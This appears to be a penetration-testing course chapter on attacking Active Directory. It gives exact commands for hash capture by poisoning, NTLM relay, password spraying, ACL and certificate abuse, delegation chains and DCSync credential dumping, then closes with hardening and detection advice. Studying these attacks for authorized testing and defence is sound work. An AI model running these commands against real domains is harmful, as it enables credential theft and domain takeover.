---
title: "Active Directory Attacks: Poisoning, ACLs, Trusts & DCSync"
description: "Complete AD exploitation playbook with exact tool syntax: LLMNR/NBT-NS poisoning, NTLM relay, lockout-safe spraying, ACL/Shadow Credentials abuse, Kerberos delegation (Unconstrained/Constrained/RBCD), PetitPotam/noPac/PrintNightmare, AD CS (ESC1-ESC8), Trusts, DCSync, and hardening."
chapter: 10
phase: "Active Directory"
difficulty: "advanced"
order: 10
tags: ["active-directory", "ntlmrelayx", "dcsync", "kerberos", "acls", "trusts", "adcs", "coercion"]
relatedLinks:
  - label: "Kerberoasting & AS-REP Roasting (Full Guide)"
    href: "/blog/kerberoasting-and-asrep-roasting/"
  - label: "Forest & Sauna — HTB AD Notes"
    href: "/labs/forest/"
---

## Operational Flow

Enterprise Active Directory compromises follow a repeatable chain: **initial foothold** (poisoning, relay, spraying, GPP, exposed shares) → **domain privilege escalation** (Kerberoasting, ACL/Shadow Credentials, delegation, AD CS) → **domain dominance** (`DCSync`, Golden Ticket, child-to-parent trust escalation).

---

## 1. Initial Foothold Attacks

### A. LLMNR / NBT-NS / mDNS Poisoning

When DNS fails to resolve a hostname, Windows falls back to local broadcast/multicast queries (**LLMNR** UDP `5355`, **NBT-NS** UDP `137`, **mDNS** UDP `5353`). An attacker on the same L2 segment responds to impersonate the host and capture **Net-NTLMv2** challenge-response hashes.

```bash
# Linux (Responder) — capture hashes (crack offline with hashcat -m 5600)
sudo responder -I eth0 -dwv

# Windows (Inveigh)
Import-Module .\Inveigh.ps1
Invoke-Inveigh -ConsoleOutput Y -LLMNR Y -NBNS Y -SMB Y
```

### B. NTLM / SMB Relay (`ntlmrelayx.py`)

When **SMB signing is disabled** (or LDAP/AD CS HTTP lacks signing/EPA), live NTLM authentication can be relayed directly to target hosts without cracking any password:

```bash
# 1. Generate list of hosts with SMB signing disabled
nxc smb 10.10.10.0/24 --gen-relay-list relay_targets.txt

# 2. Set SMB = Off and HTTP = Off in /etc/responder/Responder.conf, then start Responder
sudo responder -I eth0 -wv

# 3. Relay to SMB (dumps SAM by default, or executes command with -c)
impacket-ntlmrelayx -tf relay_targets.txt -smb2support -c "whoami"

# Relay to LDAPS for ACL escalation / Shadow Credentials / RBCD:
impacket-ntlmrelayx -t ldaps://<DC_IP> -smb2support --escalate-user <YOUR_USER>
impacket-ntlmrelayx -t ldaps://<DC_IP> -smb2support --shadow-credentials --shadow-target '<COMPUTER$>'
```

> **Note:** Same-host NTLM reflection is mitigated since MS08-068. Cross-host relaying requires SMB signing (or LDAP signing / AD CS EPA) disabled on the **destination**.

### C. Lockout-Safe Password Spraying

Always check `nxc smb <DC_IP> -u <USER> -p <PASS> --pass-pol` **before** spraying. Spray **1–2 passwords across all users**, then wait beyond the lockout observation window:

```bash
# NetExec SMB spray
nxc smb <DC_IP> -u users.txt -p 'Spring2026!' --continue-on-success

# Kerberos spray (faster & quieter against some 4625 pipelines)
kerbrute passwordspray --dc <DC_IP> -d corp.local users.txt 'Spring2026!'
```

### D. Kerberoasting & AS-REP Roasting

For complete protocol internals, RC4 vs AES cryptography, Windows (`Rubeus`) + Linux (`Impacket`) workflows, and Hashcat modes (`13100`, `19700`, `18200`), see [Kerberoasting & AS-REP Roasting](/blog/kerberoasting-and-asrep-roasting/).

---

## 2. ACL Abuse & Shadow Credentials (`bloodyAD` / `pywhisker`)

```bash
# ForceChangePassword (reset target password directly)
bloodyAD --host <DC_IP> -d corp.local -u '<USER>' -p '<PASS>' set password '<TARGET>' 'NewP@ss2026!'

# AddMember (add controlled principal to privileged group)
bloodyAD --host <DC_IP> -d corp.local -u '<USER>' -p '<PASS>' add groupMember '<GROUP>' '<USER>'

# GenericAll / GenericWrite -> Shadow Credentials (writes msDS-KeyCredentialLink, no password reset!)
pywhisker -d corp.local -u '<USER>' -p '<PASS>' --target '<TARGET>' --action add --filename shadow
certipy-ad auth -pfx shadow.pfx -dc-ip <DC_IP>

# Grant yourself DCSync rights via WriteDacl / GenericAll on domain root
bloodyAD --host <DC_IP> -d corp.local -u '<USER>' -p '<PASS>' add genericAll 'DC=corp,DC=local' '<USER>'
```

> **Why Shadow Credentials works without resetting the password:** Active Directory stores alternate asymmetric public keys (`KEYCREDENTIALLINK_BLOB` / X.509 certificate metadata) inside the target's `msDS-KeyCredentialLink` attribute for Windows Hello for Business. Writing an attacker-generated public key allows PKINIT authentication (`AS-REQ` signed with the private key). The KDC returns a TGT encrypted with a session key **plus** the account's NT hash encrypted inside `PAC_CREDENTIAL_INFO` (`UnPAC-the-Hash`), enabling offline extraction without modifying `unicodePwd` or disrupting the user.

---

## 3. Kerberos Delegation & `S4U` Abuse

Kerberos Delegation solves the double-hop problem—allowing a service or server to impersonate incoming users to downstream services.

| Delegation Type | Risk | Key Commands |
|---|---|---|
| **Unconstrained Delegation** | Compromise host → steal TGT of **any** user (including DA / `DC$`) authenticating to it | Coerce DC auth (`PetitPotam`) while capturing TGTs with `Rubeus.exe monitor /interval:5` |
| **Constrained Delegation (KCD)** | Host can request ST for any user to listed `msDS-AllowedToDelegateTo` SPNs (`S4U2Self` + `S4U2Proxy`) | `impacket-getST -spn cifs/target.corp.local -impersonate Administrator -dc-ip <DC_IP> corp.local/svc:'pass'` |
| **RBCD (Resource-Based)** | Write `msDS-AllowedToActOnBehalfOfOtherIdentity` on target computer object | Add fake computer (`impacket-addcomputer`), write RBCD attribute (`impacket-rbcd`), impersonate DA via `impacket-getST` |

```bash
# Complete RBCD chain (requires Write/GenericAll on target computer + ms-DS-MachineAccountQuota > 0)
impacket-addcomputer -computer-name 'FAKEPC$' -computer-pass 'Pass123!' -dc-ip <DC_IP> corp.local/'<USER>':'<PASS>'
impacket-rbcd -delegate-from 'FAKEPC$' -delegate-to 'TARGET$' -action write -dc-ip <DC_IP> corp.local/'<USER>':'<PASS>'
impacket-getST -spn 'cifs/target.corp.local' -impersonate Administrator -dc-ip <DC_IP> corp.local/'FAKEPC$':'Pass123!'
export KRB5CCNAME=Administrator.ccache
impacket-psexec -k -no-pass corp.local/Administrator@target.corp.local
```

> **How `S4U2Self` + `S4U2Proxy` mints an `Administrator` ticket internally:**
> 1. **`S4U2Self`**: `FAKEPC$` sends a `TGS-REQ` with `PA-FOR-USER` naming `Administrator` to itself. Because `FAKEPC$` holds a valid TGT and requests a ticket **for itself**, the KDC trusts it and returns a service ticket for `Administrator -> FAKEPC$` (including a signed PAC). *(In RBCD, the KDC issues this ticket even when `FAKEPC$` lacks `TRUSTED_TO_AUTH_FOR_DELEGATION`.)*
> 2. **`S4U2Proxy`**: `FAKEPC$` embeds that `S4U2Self` ticket in `additional-tickets` and asks the KDC for `cifs/target.corp.local`. The KDC inspects **`TARGET$`**'s `msDS-AllowedToActOnBehalfOfOtherIdentity` security descriptor; seeing `FAKEPC$` allowed, it issues a real `Administrator -> cifs/target.corp.local` service ticket.

---

## 4. Notable Coercion & AD CVEs

Verify patch levels and **authorization scope** before testing:

- **PetitPotam (`MS-EFSRPC`) / PrinterBug (`MS-RPRN`):** Coerce a DC or server to initiate outbound NTLM authentication—lethal when chained with **Unconstrained Delegation** or **AD CS ESC8**.
- **PrintNightmare (`CVE-2021-34527`):** Loads an arbitrary DLL via Print Spooler (`Spooler`).
- **noPac (`CVE-2021-42278` / `CVE-2021-42287`):** `sAMAccountName` spoofing + Kerberos PAC confusion allowing a low-priv user to obtain a Domain Admin service ticket.

---

## 5. AD CS (Certificate Services) Abuse (`certipy-ad`)

```bash
# 1. Enumerate vulnerable templates, CAs & HTTP enrollment endpoints
certipy-ad find -u '<USER>' -p '<PASS>' -dc-ip <DC_IP> -vulnerable -stdout

# 2. ESC1: enroll certificate specifying Domain Admin UPN in SAN
certipy-ad req -u '<USER>' -p '<PASS>' -ca '<CA_NAME>' -target <CA_HOST> \
  -template '<VULN_TEMPLATE>' -upn 'Administrator@corp.local'

# 3. Authenticate via PKINIT -> returns TGT (.ccache) + NT hash (UnPAC-the-Hash)
certipy-ad auth -pfx administrator.pfx -dc-ip <DC_IP>

# 4. ESC8: HTTP Web Enrollment relay (chain with PetitPotam!)
impacket-ntlmrelayx -t http://<CA_HOST>/certsrv/certfnsh.asp -smb2support --adcs --template DomainController
```

---

## 6. Domain Trusts & `DCSync`

```powershell
# Enumerate trusts from Windows
Get-DomainTrust
Get-DomainTrustMapping
nltest /domain_trusts /all_trusts
```

- **Child → Parent Domain (same forest):** Forge an `ExtraSids` Golden Ticket adding `<ROOT_DOMAIN_SID>-519` (`Enterprise Admins`) to cross into the parent domain.
- **Cross-Forest Trust:** Enumerate foreign group memberships, shared ACLs, cross-trust Kerberoasting, and MSSQL links.

```bash
# DCSync (requires GetChanges + GetChangesAll on domain root)
impacket-secretsdump '<DOMAIN>/<USER>:<PASS>'@<DC_IP> -just-dc-ntlm
impacket-secretsdump -just-dc-user krbtgt '<DOMAIN>/<USER>:<PASS>'@<DC_IP>
```

```cmd
# Windows (Mimikatz)
lsadump::dcsync /domain:corp.local /user:krbtgt
```

---

## 7. Defensive Detection, Hardening & References

- Disable **LLMNR**, **NBT-NS**, and **WPAD** via GPO.
- **Require SMB Signing**, **LDAP Signing + Channel Binding**, and **AD CS EPA** across all domain hosts.
- Set **`ms-DS-MachineAccountQuota = 0`** and disable Print Spooler on Domain Controllers.
- Monitor **Event ID `4662`** (replication GUIDs `1131f6aa-9c07-11d1-f79f-00c04fc2dcd2` / `1131f6ad-9c07-11d1-f79f-00c04fc2dcd2`) for `DCSync`, **`4769`** (`0x17` RC4) for Kerberoasting, and **`4886`/`4887`** for suspicious AD CS certificate issuance.

- SpecterOps — [Certified Pre-Owned: Abusing AD CS](https://posts.specterops.io/certified-pre-owned-d95910965cd2)
- Certipy — [Official GitHub Documentation](https://github.com/ly4k/Certipy)
- MITRE ATT&CK — [T1003.006: DCSync](https://attack.mitre.org/techniques/T1003/006/), [T1557.001: LLMNR/NBT-NS Poisoning](https://attack.mitre.org/techniques/T1557/001/), [T1649: AD CS Abuse](https://attack.mitre.org/techniques/T1649/)
